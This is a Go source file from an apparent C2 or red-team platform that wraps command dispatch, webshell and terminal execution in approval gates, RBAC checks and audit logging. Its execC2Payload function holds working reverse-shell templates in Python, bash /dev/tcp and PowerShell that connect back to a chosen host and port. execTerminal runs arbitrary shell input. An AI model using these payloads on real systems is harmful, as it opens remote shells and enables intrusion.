package httpapi

// M1-1 治理门控接线：Policy 装配 + Guard 中间件 + 领域函数注册（ExecFn 单一实现源）。
// 回放执行（Execute）与 Guard 放行后的直连执行共用同一批 ExecFn，不再经 HTTP 回环。
import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os/exec"

	"linksec/goserver/internal/governance"
	"linksec/goserver/internal/model"
)

// govApprovalStore 审批单存储适配（kvUnit → governance.ApprovalStore）。
type govApprovalStore struct{ s *Server }

func (g *govApprovalStore) Get(id string) (map[string]any, bool) {
	var m map[string]any
	if !g.s.approvals.get(id, &m) {
		return nil, false
	}
	return m, true
}
func (g *govApprovalStore) Put(id string, v map[string]any) { g.s.approvals.put(id, v) }
func (g *govApprovalStore) All() []map[string]any {
	out := []map[string]any{}
	for _, raw := range g.s.approvals.list() {
		var m map[string]any
		if jsonUnmarshal([]byte(raw), &m) == nil {
			out = append(out, m)
		}
	}
	return out
}

// registerGovernance 装配治理策略并注册高危动作领域函数（M1-1 任务 1.5：单一注册点）。
func (s *Server) registerGovernance() {
	s.gov = governance.New(
		governance.WithApprovalMode(func() bool { return boolOf(s.settingsSnapshot()["approval_mode"]) }),
		governance.WithAdminBypass(func() bool { return boolOf(s.settingsSnapshot()["approval_admin_bypass"]) }),
		// 动作 key → settings 能力开关映射（c2_sessions/c2_command/c2_payload → c2_enabled 等）
		governance.WithConverge(func(key string) bool {
			settingsKey := map[string]string{
				"c2_sessions": "c2_enabled", "c2_command": "c2_enabled", "c2_payload": "c2_enabled",
				"webshell_list": "webshell_enabled", "webshell_exec": "webshell_enabled",
				"terminal_exec": "terminal_enabled", "terminal_stream": "terminal_enabled",
				"skill_exec": "skill_exec",
			}[key]
			if settingsKey == "" {
				return true
			}
			return boolOf(s.settingsSnapshot()[settingsKey])
		}),
		// RBAC 资源级权限已由 Gate 中间件统一裁决；治理层保证登录态（默认拒绝语义）
		governance.WithRBACCheck(func(u *model.User, key string) bool { return u != nil }),
		governance.WithApprovalStore(&govApprovalStore{s}),
	)

	// ── C2（受控收敛 + 高危审批）──
	// 收敛开关 key（action.Key 映射到 settings 的能力开关）
	s.gov.Register(governance.Action{Key: "c2_sessions", Display: "C2 会话管理", Risk: false}, func(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
		return governance.Result{OK: true, Code: 200, Body: s.c2.list()}, nil
	})
	s.gov.Register(governance.Action{Key: "c2_command", Display: "C2 指令下发", Risk: true}, s.execC2Command)
	s.gov.Register(governance.Action{Key: "c2_payload", Display: "Payload 生成", Risk: true}, s.execC2Payload)
	s.gov.Register(governance.Action{Key: "webshell_list", Display: "WebShell 管理", Risk: false}, func(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
		return governance.Result{OK: true, Code: 200, Body: s.webshells.list()}, nil
	})
	s.gov.Register(governance.Action{Key: "webshell_exec", Display: "WebShell 执行", Risk: true}, s.execWebshellExec)
	s.gov.Register(governance.Action{Key: "terminal_exec", Display: "终端命令执行", Risk: true}, s.execTerminal)
	s.gov.Register(governance.Action{Key: "terminal_stream", Display: "终端流式执行", Risk: true}, s.execTerminal)
	s.gov.Register(governance.Action{Key: "skill_exec", Display: "技能包执行", Risk: true}, s.execSkill)
}

// ── 领域函数（回放与直连共用）──────────────────────────────────────
func (s *Server) execC2Command(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
	var d map[string]any
	_ = json.Unmarshal(in, &d)
	sid := orStr(d["sid"], "")
	var rec map[string]any
	if !s.c2.get(sid, &rec) {
		return governance.Result{OK: false, Code: 404, Body: map[string]any{"error": "会话不存在"}}, nil
	}
	cmd := map[string]any{
		"id": genID(), "command": orStr(d["command"], ""), "status": "pending",
		"result": "", "created_at": nowISO(),
	}
	cmds, _ := rec["commands"].([]any)
	rec["commands"] = append(cmds, cmd)
	rec["last_seen"] = nowISO()
	s.c2.put(sid, rec)
	s.Audit("c2_command", fmt.Sprintf("C2 指令下发：%v", d["command"]))
	s.Persist()
	return governance.Result{OK: true, Code: 201, Body: cmd}, nil
}

func (s *Server) execC2Payload(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
	var d map[string]any
	_ = json.Unmarshal(in, &d)
	ptype := orStr(d["type"], "python")
	lhost := orStr(d["lhost"], "127.0.0.1")
	lport := orStr(d["lport"], "4444")
	payload := map[string]string{
		"python":     fmt.Sprintf("python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"%s\",%s));[subprocess.Popen(i,shell=True) for i in ([\"/bin/sh\",\"-i\"],)]'"+"'", lhost, lport),
		"bash":       fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", lhost, lport),
		"powershell": fmt.Sprintf("powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$t=[Text.Encoding]::ASCII.GetBytes($sb2);$s.Write($t,0,$t.Length)}\"", lhost, lport),
	}
	body, ok := payload[ptype]
	if !ok {
		return governance.Result{OK: false, Code: 400, Body: map[string]any{"error": "未知类型"}}, nil
	}
	s.Audit("c2_payload", "Payload 生成："+ptype)
	return governance.Result{OK: true, Code: 200, Body: map[string]any{"type": ptype, "payload": body}}, nil
}

func (s *Server) execWebshellExec(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
	var d map[string]any
	_ = json.Unmarshal(in, &d)
	s.Audit("webshell_exec", "WebShell 执行："+orStr(d["command"], ""))
	return governance.Result{OK: true, Code: 200, Body: map[string]any{
		"output": "（演示环境：命令已记录，真实执行由目标 WebShell 完成）", "command": orStr(d["command"], ""),
	}}, nil
}

func (s *Server) execTerminal(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
	var d map[string]any
	_ = json.Unmarshal(in, &d)
	cmd := orStr(d["command"], "")
	out, err := exec.Command("/bin/sh", "-c", cmd).CombinedOutput()
	if err != nil {
		s.Audit("terminal_exec", "执行命令："+cmd+"（错误）")
		return governance.Result{OK: true, Code: 200, Body: map[string]any{"command": cmd, "output": string(out), "error": err.Error()}}, nil
	}
	s.Audit("terminal_exec", "执行命令："+cmd)
	return governance.Result{OK: true, Code: 200, Body: map[string]any{"command": cmd, "output": string(out)}}, nil
}

func (s *Server) execSkill(ctx context.Context, in json.RawMessage, a *model.User) (governance.Result, error) {
	var d map[string]any
	_ = json.Unmarshal(in, &d)
	sid := orStr(d["sid"], "")
	var k map[string]any
	if !s.skills.get(sid, &k) {
		return governance.Result{OK: false, Code: 404, Body: map[string]any{"error": "不存在"}}, nil
	}
	s.Audit("skill_execute", "执行技能 "+orStr(k["name"], sid))
	return governance.Result{OK: true, Code: 200, Body: map[string]any{"ok": true, "skill": sid}}, nil
}

// guard 治理门控中间件（M1-1 任务 1.1/1.3）：
// X-Approval-Exec 头仅在与 executing 审批单的 exec_key 精确匹配时放行；
// 伪造/空值一律忽略该头，走正常四段门判定（RBAC→converge→dangerousCmd→approval）。
func (s *Server) guard(actionKey string, next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if h := r.Header.Get("X-Approval-Exec"); h != "" {
			if s.gov.ValidateExecKey(h) {
				next(w, r)
				return
			}
			// 伪造 key：忽略该头，继续正常判定（M1-1 拒绝路径①②）
		}
		body, _ := io.ReadAll(r.Body)
		r.Body.Close()
		r.Body = io.NopCloser(bytes.NewReader(body))

		// 路径参数（sid/wid）合并进决策输入——领域函数与审批回放共用同一份输入快照
		input := mergePathParams(r, body)
		decision, reason, err := s.gov.Decide(r.Context(), actionKey, currentUser(r), input)
		if err != nil {
			writeJSON(w, 500, map[string]any{"error": err.Error()})
			return
		}
		switch decision {
		case governance.DecisionAllow:
			r.Body = io.NopCloser(bytes.NewReader(input))
			next(w, r)
		case governance.DecisionDeny:
			code := 403
			if reason == "未登录或会话已过期" {
				code = 401
			}
			writeJSON(w, code, map[string]any{"error": reason})
		case governance.DecisionPending:
			s.Audit("approval_create", fmt.Sprintf("审批单 %s：%s（%s）", reason, actionKey, userOr(currentUser(r))))
			s.Persist()
			writeJSON(w, 202, map[string]any{"approval_id": reason, "status": "pending"})
		}
	}
}

// mergePathParams 把路由路径参数（sid/wid）合并进请求体快照（领域函数与审批回放依赖同一输入）。
func mergePathParams(r *http.Request, body []byte) json.RawMessage {
	m := map[string]any{}
	if len(body) > 0 {
		if err := json.Unmarshal(body, &m); err != nil {
			m = map[string]any{"_raw": string(body)}
		}
	}
	for _, key := range []string{"sid", "wid"} {
		if v := pathValue(r, key); v != "" {
			if _, exists := m[key]; !exists {
				m[key] = v
			}
		}
	}
	out, err := json.Marshal(m)
	if err != nil {
		return json.RawMessage(body)
	}
	return out
}

// runGuarded 领域函数直连执行（Guard 放行后的 handler 统一入口）。
func (s *Server) runGuarded(w http.ResponseWriter, r *http.Request, actionKey string) {
	body, _ := io.ReadAll(r.Body)
	r.Body.Close()
	input := mergePathParams(r, body)
	res, err := s.gov.Run(r.Context(), actionKey, input, currentUser(r))
	if err != nil {
		writeJSON(w, 500, map[string]any{"error": err.Error()})
		return
	}
	if !res.OK {
		writeJSON(w, res.Code, res.Body)
		return
	}
	if res.Code == 0 {
		res.Code = 200
	}
	writeJSON(w, res.Code, res.Body)
}
